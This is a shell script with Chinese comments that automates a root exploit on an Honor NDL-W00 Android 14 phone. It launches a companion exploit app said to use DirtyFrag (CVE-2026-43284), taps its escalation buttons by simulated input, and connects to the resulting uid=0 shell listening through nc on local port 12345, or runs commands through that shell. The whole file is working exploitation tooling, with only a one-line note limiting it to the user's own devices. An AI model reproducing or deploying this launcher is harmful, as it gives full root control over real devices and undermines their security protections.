#!/system/bin/sh
# ============================================================
#  DirtyFrag-NDL-W00 · MT管理器一键 root shell
# ------------------------------------------------------------
#  适用：荣耀 NDL-W00（SM6225 / Android 14 / MagicOS 8.0, user 构建）
#  原理：DirtyFrag (CVE-2026-43284) 页缓存写 → hook init 域
#        → setexec 转入 shell 域 → nc 监听 127.0.0.1:12345
#  用法：
#    sh mt_root.sh                 进入交互式 root shell（未监听时自动触发）
#    sh mt_root.sh 'id; getenforce'  在 root shell 中执行命令并打印输出
#  说明：
#    * 得到的是 uid=0 + 全 CapEff、但 SELinux 域为 u:r:shell:s0 的 shell；
#      SELinux 仍是 Enforcing，setenforce 0 不可用（user 构建 + 策略无权限）。
#    * 每次开机只能触发一次（/dev/df 一次性 guard）；监听建立后本 boot 内
#      可反复连接；重启后需重新运行本脚本（先解锁屏幕）。
#  仅限自有设备安全研究使用。
# ============================================================

PORT=12345
PORT_HEX=3039
BASE_W=1200
BASE_H=1920
TAP_X=600
TAP_Y=1752

say() { printf '%s\n' "$*"; }

# 是否有 root shell 监听在 $PORT（/proc/net/tcp(6) 中 state=0A 即 LISTEN）
listening() {
  awk -v hex="$PORT_HEX" '
    $2 ~ (":" hex "$") && $4 == "0A" { f = 1 }
    END { if (f) exit 0; exit 1 }
  ' /proc/net/tcp /proc/net/tcp6 2>/dev/null
}

# 在已监听的 root shell 里执行命令并打印输出（以哨兵行截断）
run_cmd() {
  marker="__MT_END_$$__"
  { printf '%s\n' "$1"; printf 'echo %s\n' "$marker"; sleep 1.5; } \
    | nc -w 5 127.0.0.1 "$PORT" 2>/dev/null \
    | awk -v m="$marker" '$0 == m { exit } { print }'
}

# 自动触发：拉起 app → 点“开始提权” → 1.4s 后点“确认提权” → 等监听
# 返回码：0 成功；11 未安装 app；12 锁屏；13 超时未监听
trigger() {
  pm path df.root >/dev/null 2>&1 || return 11

  input keyevent KEYCODE_WAKEUP >/dev/null 2>&1
  sleep 0.5

  # 部分机器锁屏时 mDreamingLockscreen 仍可能为 false，只能尽力检查
  if dumpsys window 2>/dev/null | grep -q 'mDreamingLockscreen=true'; then
    return 12
  fi

  # 按钮坐标按分辨率等比缩放（设计基准 1200x1920，按钮中心 600,1752）
  size=$(wm size 2>/dev/null | awk '/Physical size/ { print $3; exit }')
  w=${size%x*}
  h=${size#*x}
  case "${w}${h}" in
    ''|*[!0-9]*) w=$BASE_W; h=$BASE_H ;;
  esac
  x=$(( w * TAP_X / BASE_W ))
  y=$(( h * TAP_Y / BASE_H ))

  am start -n df.root/.MainActivity >/dev/null 2>&1 \
    || am start -n "$(cmd package resolve-activity --brief df.root 2>/dev/null | tail -1)" >/dev/null 2>&1
  sleep 2

  input tap "$x" "$y"        # 开始提权
  sleep 1.4
  input tap "$x" "$y"        # 确认提权

  i=0
  while [ "$i" -lt 30 ]; do
    listening && return 0
    sleep 0.5
    i=$(( i + 1 ))
  done
  return 13
}

main() {
  if listening; then
    say "[*] 已检测到 root shell 监听 127.0.0.1:${PORT}"
  else
    say "[*] 未发现监听，尝试触发 DirtyFrag …"
    if ls -f /dev 2>/dev/null | grep -qx df; then
      say "[!] /dev/df 已存在：本次开机已触发过（一次性 guard 已消耗）。"
      say "    请重启手机 → 解锁屏幕 → 再运行本脚本。"
      exit 2
    fi
    trigger
    rc=$?
    case "$rc" in
      0)  say "[+] 触发成功：uid=0 root shell 已就绪（域 u:r:shell:s0，SELinux 仍 Enforcing）" ;;
      11) say "[!] 未安装 df.root，请先安装 exploit/DirtyFrag-root.apk"
          exit 3 ;;
      12) say "[!] 屏幕处于锁屏，请先解锁并停留在桌面"
          exit 4 ;;
      13) say "[!] 已执行点击但 15 秒内未监听到 ${PORT} 端口。"
          say "    请确认：屏幕已解锁且未被弹窗遮挡；本次开机尚未触发过。"
          exit 5 ;;
      *)  say "[!] 触发失败（rc=$rc）"
          exit 1 ;;
    esac
    sleep 0.3
  fi

  if [ "$#" -gt 0 ]; then
    run_cmd "$*"
    exit 0
  fi

  say "[*] 进入 root shell（输入 exit 退出）"
  say "    提示：uid=0，SELinux 域 u:r:shell:s0，getenforce 仍为 Enforcing。"
  exec nc 127.0.0.1 "$PORT"
}

main "$@"
